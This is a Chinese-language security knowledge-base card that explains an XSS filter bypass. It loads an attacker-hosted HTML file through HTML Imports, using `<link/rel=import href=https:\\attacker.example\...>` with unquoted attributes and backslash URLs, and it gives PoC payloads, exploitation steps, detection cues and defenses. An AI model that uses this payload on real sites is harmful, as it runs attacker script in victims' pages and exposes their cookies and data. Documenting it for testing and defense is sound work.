---
id: web-generic-xss-link-rel-import-external-html-filter-bypass
title: XSS 过滤绕过：<link/rel=import href=外部HTML> 经 HTML Imports 加载并执行其中 <script>——无引号属性、反斜杠代斜杠、rel 配 href，绕过 script/img/on* 黑名单
type: scenario
domain: web
path: web/generic/xss
technique: xss-link-rel-import-html-imports-external-html-filter-bypass
tags:
- web
- xss
- filter-bypass
- link
- html-imports
- attribute
- no-quotes
- backslash-url
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1416
  verified_at: '2026-12-20T09:06:18+08:00'
  notes: 已对照原文核对并修正：原文实际被过滤的是 <script>、<img src=# onload=...>、<tag onxxx=...>，<iframe src=.> 能保存并在 raw 视图生效但无法加载外部脚本，卡片已据此把 iframe 从黑名单表述中移除；link/rel=import 无引号、反斜杠代斜杠、rel 需配 href、禁止 ', ", // 等约束与原文一致；HTML Imports 支持范围与 Chrome 73 移除为通用背景知识。
url: /docs/web/generic/xss/web-generic-xss-link-rel-import-external-html-filter-bypass/
draft: false
kb_aliases:
- link rel=import XSS
- HTML Imports XSS
- link 标签 XSS 绕过
- 无引号属性 XSS
- 反斜杠 URL 绕过 // 过滤
- link/rel=import href
---

## 一句话结论

当富文本编辑/回显的 XSS 过滤把 `<script>`、`<img src=# onload=...>`、`<tag onxxx=...>` 等常见向量挡掉，且 payload 中不允许出现 `'`、`"`、`//` 时（原文 `<iframe src=.>` 能保存并在 raw 视图生效，但无法借它加载外部脚本或执行任意 JS），仍可用 `<link rel=import href=...>`（HTML Imports）加载攻击者控制的 HTML 文档，文档内的 `<script>` 会在当前页面执行；按过滤约束写成 `<link/rel=import href=https:\\attacker.example\background.html>`（无引号、`/` 分隔标签名与属性、反斜杠代替斜杠），`background.html` 内放 `<script>alert(1)</script>` 即弹窗成功。

## 原理

- **HTML Imports 载体**：Chromium/Blink（Chrome ≤72）支持 `<link rel="import" href="url">`，把 url 指向的 HTML 文档导入当前页面；导入文档内的 `<script>` 会被解析并执行（执行上下文为当前页面）。URL 指向的是 HTML 文件（如 `background.html`），不是 `.js`；Firefox/Safari 从未支持，Chrome 73（2019）起移除；原文受害者是无头 Chrome 69 bot，当时可用。
- **为什么能过黑名单**：
  - 过滤只拦 `<script>`、`<img src=# onload=...>`、`<tag onxxx=...>` 等常见向量（原文 `<iframe src=.>` 能保存并在 viewer 的 raw 中生效，但不能加载外部脚本/执行任意 JS）；`<link>` 标签不在黑名单（通常只被当作加载样式表/资源）。
  - HTML 属性值不加引号也是合法语法：`rel=import`、`href=...` 直接用空格分隔；payload 用 `/` 紧贴标签名做分隔（`<link/rel=import ...>`，HTML 解析器把 `/` 当分隔符），从而完全不依赖被禁的引号。
  - URL 里的反斜杠：WHATWG URL 规范对 special scheme（http/https）把 `\` 视同 `/`，`href=https:\\host\background.html` 实际请求 `https://host/background.html`；这样绕开对 `//` 字符串的拦截（`'`、`"`、`//` 在禁止列表）。
  - 过滤要求 `rel` 不能单独出现——导入本来就要带 `href`，一并写上即可满足。
- **执行链**：存储内容被管理员/访客页面渲染 → 浏览器看到 `<link rel=import>` → 拉取 background.html → 其中的 `<script>` 在页面上下文执行（可访问同源 DOM/Cookie、发同源 XHR）。
- **边界**：仅 Chromium ≤72 有效，现代 Chrome 已不支持 HTML Imports；过滤若拦 `<link`、`rel=`、`import`、反斜杠或加 CSP（限定来源/禁 inline script）则失效；原文场景无 CSP。

## 触发条件

- 存在可写 HTML 的存储点（富文本编辑、分享内容等）且回显时不过滤 HTML 或过滤很弱。
- 过滤器黑名单 `<script>`、`<img onerror>`、`<tag onxxx=...>` 等事件属性，且禁用 `'`、`"`、`//`，但未拦截 `<link>`、`rel=import`、无引号属性与反斜杠。
- 受害者浏览器支持 HTML Imports（Chrome/Chromium 内核 ≤72；原文为 Chrome 69 无头管理员 bot）。
- 攻击者能托管一个 HTML 文件（内含脚本）。

## 利用步骤

1. 探测过滤规则：提交 `<script>`、`<img src=# onload=...>`、`<x onxxx=...>` 等观察哪些被拦（原文这些被挡，且 `'`、`"`、`//` 不可用；`<iframe src=.>` 能保存并在 raw 视图生效，但无法借此加载外部脚本）。
2. 托管 HTML 文档 `background.html`，内容 `<script>/* 载荷 */</script>`。
3. 构造绕过 payload：`<link/rel=import href=https:\\attacker.example\background.html>`（无引号、反斜杠代斜杠、`/` 分隔标签名）。
4. 提交到存储点；待管理员 bot/访客访问该页面时，`link rel=import` 触发导入并执行脚本（原文得到 `alert(1)` 弹窗）。
5. 把脚本换成实际利用代码（同源 XHR 读页面、发请求等）。

## PoC

```html
<link/rel=import href=https:\\attacker.example\background.html>
```

```html
<!-- https://attacker.example/background.html -->
<script>alert(1)</script>
```

注：`\\` 与 `\` 均为反斜杠；浏览器按 URL 规范把 https 特殊协议中的 `\` 规范为 `/`，实际请求 `https://attacker.example/background.html`。

## 变体与关联

- 关联：[[web-generic-xss-auto-trigger-tag-event-vectors]]（无过滤场景下把 `<link rel=import>` 列为自动触发向量之一，未展开无引号/反斜杠绕过写法与外部 HTML 形态）。
- 关联：[[web-generic-xss-scriptless-execution-vectors]]（script 被过滤时的替代载体清单）。
- 变体：引号可用时写标准形式 `<link rel="import" href="https://attacker.example/x.html">`；`//` 未被拦时直接用 `https://`；导入文档里也可用相对路径 `<script src>`。
- 变体（现代替代）：HTML Imports 已废弃，同等“引入攻击者受控文档执行脚本”的思路在支持 `<iframe srcdoc>`、`<object data=...>`、`<embed>` 或 SVG `<use>` 等场景下另找载体。
- 边界：Firefox/Safari 不支持 HTML Imports；Chrome 73+ 移除；CSP 与标签白名单可阻断。

## 检测与防御

- 检测：用户内容中出现 `<link`、`rel=import`、`import` 关键字，或无引号属性（`href=https:\\`）与反斜杠 URL；CSP 报告中被导入的跨域资源。
- 防御：对富文本用标签/属性白名单（只保留 `a`/`b`/`p` 等少数标签，属性强制加引号并过滤 `link`/`import`）；输出 HTML 编码；部署 CSP（`script-src` 限定来源、禁 inline）；使用不支持 HTML Imports 的现代浏览器；对 URL 做规范化后校验 scheme/主机。
- 说明：HTML Imports 已被 Chrome 73 移除，本向量针对旧内核/历史环境与弱过滤场景。
